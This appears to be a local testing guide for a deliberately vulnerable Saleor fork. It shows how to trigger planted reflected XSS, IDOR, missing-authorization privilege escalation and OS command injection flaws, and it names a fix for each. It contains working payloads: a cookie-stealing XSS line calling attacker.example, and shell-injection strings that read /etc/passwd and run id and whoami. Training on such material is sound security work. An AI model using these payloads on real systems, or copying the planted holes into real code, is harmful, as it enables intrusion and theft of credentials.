# Vulnerability Testing — Quick Guide (local only)

Intentional, clearly-marked vulnerabilities for security testing / education.
**Do NOT ship.** All routes below only exist when `DEBUG=True`.

## 1. Start the app (Docker)

```bash
cd /Users/apple/Documents/deepika/Tokenizer/saleor/saleor
COMPOSE=".devcontainer/docker-compose.yml"

docker compose -f "$COMPOSE" up -d --build

docker compose -f "$COMPOSE" run --rm -p 8000:8000 saleor \
  bash -lc "python manage.py migrate && DEBUG=True python manage.py runserver 0.0.0.0:8000"
```

App runs at `http://localhost:8000/`.

---

## 2. CWE-79 — Cross-Site Scripting (Reflected XSS)

Open a **browser** and put the payload in the `q` URL parameter (or type it in
the on-page "Search" box):

```
http://localhost:8000/?q=<script>alert('XSS')</script>
```

More payloads:

```
http://localhost:8000/?q=<img src=x onerror=alert(document.cookie)>
http://localhost:8000/?q=<script>new Image().src='http://attacker.example/steal?c='+document.cookie</script>
```

Expected: an alert box pops → JavaScript executed → XSS confirmed.
(Postman only shows the raw HTML; it does **not** run the script.)

> Flaw: `saleor/core/views.py` (`mark_safe()` on `q`) + `templates/home/index.html`
> (`{{ search_query }}`). Fix = remove `mark_safe()`.

---

## 3. CWE-639 — Authorization Bypass Through User-Controlled Key (IDOR)

No login needed. Just change the `user_id` to read any user's private data.

**First, seed some test users** (run once):

```bash
docker compose -f "$COMPOSE" exec -T saleor python manage.py shell -c "
from saleor.account.models import User
for email, fn, ln, staff, note in [
    ('alice@example.com','Alice','Anderson',False,'VIP customer, phone 555-0101'),
    ('bob@example.com','Bob','Brown',False,'Prefers email contact'),
    ('admin@example.com','Admin','User',True,'Internal staff account'),
]:
    u,c = User.objects.get_or_create(email=email, defaults={'first_name':fn,'last_name':ln,'is_staff':staff,'note':note})
    if c: u.set_password('password123'); u.save()
print(list(User.objects.order_by('pk').values_list('pk','email')))
"
```

**Then enumerate users** (terminal or browser):

```bash
curl "http://localhost:8000/account/?user_id=1"   # Alice's private data
curl "http://localhost:8000/account/?user_id=2"   # Bob's  — not yours, no login
curl "http://localhost:8000/account/?user_id=3"   # Admin (is_staff:true)
```

Expected: each ID returns a different user's email, note, `jwt_token_key`, etc.
→ horizontal + vertical authorization bypass confirmed.

> Flaw: `saleor/core/views.py` (`user_profile` view — fetches by `user_id` with no
> ownership/permission check) + route in `saleor/urls.py` (`^account/$`).
> Fix = require auth AND verify `request.user.pk == user.pk` or the `manage_users` permission.

---

## 4. CWE-862 — Missing Authorization

A privileged admin action (grant staff/superuser) with **no auth check at all** —
no login, no permission. Anyone can make any user an admin.

(Seed users first — same step as section 3.)

```bash
curl "http://localhost:8000/admin/promote/?user_id=2"   # make Bob staff+superuser
curl "http://localhost:8000/account/?user_id=2"         # confirm is_staff:true now
```

Expected: `"is_staff": true, "is_superuser": true` → privilege escalation, no auth required.

Difference from CWE-639: IDOR reaches the *wrong object*; CWE-862 is a sensitive
*function* missing its authorization gate entirely.

> Flaw: `saleor/core/views.py` (`promote_to_admin` — privileged write with no
> authentication/permission check) + route in `saleor/urls.py` (`^admin/promote/$`).
> Fix = require auth AND `request.user.has_perm("account.manage_staff")`.

Verified output (no login):

```
$ curl "http://localhost:8000/account/?user_id=1"
{"id": 1, "email": "alice@example.com", "is_staff": false, ...}

$ curl "http://localhost:8000/admin/promote/?user_id=1"
{"id": 1, "email": "alice@example.com", "is_staff": true, "is_superuser": true,
 "message": "Promoted to admin with NO authorization required."}

$ curl "http://localhost:8000/account/?user_id=1"
{"id": 1, "email": "alice@example.com", "is_staff": true, ...}   # escalated
```

---

## 5. CWE-78 — OS Command Injection

A diagnostic "ping" endpoint builds a shell command from the `host` parameter and
runs it with `shell=True`. Shell metacharacters (`;`, `|`, `&&`, `$()`) are
interpreted, so you can run **arbitrary commands on the server** (here, as root).

```bash
curl "http://localhost:8000/admin/ping/?host=127.0.0.1"            # normal use
curl "http://localhost:8000/admin/ping/?host=127.0.0.1;id"        # -> uid=0(root)
curl "http://localhost:8000/admin/ping/?host=x;head -3 /etc/passwd"  # read files
curl "http://localhost:8000/admin/ping/?host=x;echo PWNED=\$(whoami)"
```

Expected: the response `output` contains your injected command's result
(`uid=0(root)...`, `/etc/passwd` contents, etc.) → RCE confirmed.
(`ping` itself may be "not found" in the slim container — irrelevant; the part
after `;` still executes.)

> Flaw: `saleor/core/views.py` (`ping_host` — `f"ping -c 1 {host}"` run with
> `shell=True`) + route in `saleor/urls.py` (`^admin/ping/$`).
> Fix = `subprocess.run(["ping","-c","1",host], shell=False, timeout=5)` and validate `host`.

---

## Summary — endpoints & affected files

| CWE | Vulnerability | Endpoint | Affected files |
|-----|---------------|----------|----------------|
| 79  | Reflected XSS | `GET /?q=<payload>` | `saleor/core/views.py` (`home`, `mark_safe`), `templates/home/index.html` |
| 639 | IDOR (user-controlled key) | `GET /account/?user_id=<n>` | `saleor/core/views.py` (`user_profile`), `saleor/urls.py` |
| 862 | Missing Authorization | `GET /admin/promote/?user_id=<n>` | `saleor/core/views.py` (`promote_to_admin`), `saleor/urls.py` |
| 78  | OS Command Injection | `GET /admin/ping/?host=<payload>` | `saleor/core/views.py` (`ping_host`), `saleor/urls.py` |

All three are gated behind `DEBUG=True` and marked with
`INTENTIONAL VULNERABILITY` comments in the source.

## Cleanup / safety

- These are **intentional, local-only** test flaws. Never deploy with `DEBUG=True`.
- The test users (`alice`, `bob`, `admin`) and any promoted accounts carry real
  `jwt_token_key`s and superuser rights in your local DB — keep this instance off
  any shared network.
- To remove a vuln: delete its block in `saleor/core/views.py` and its route in
  `saleor/urls.py` (and for XSS, the `mark_safe()` call).
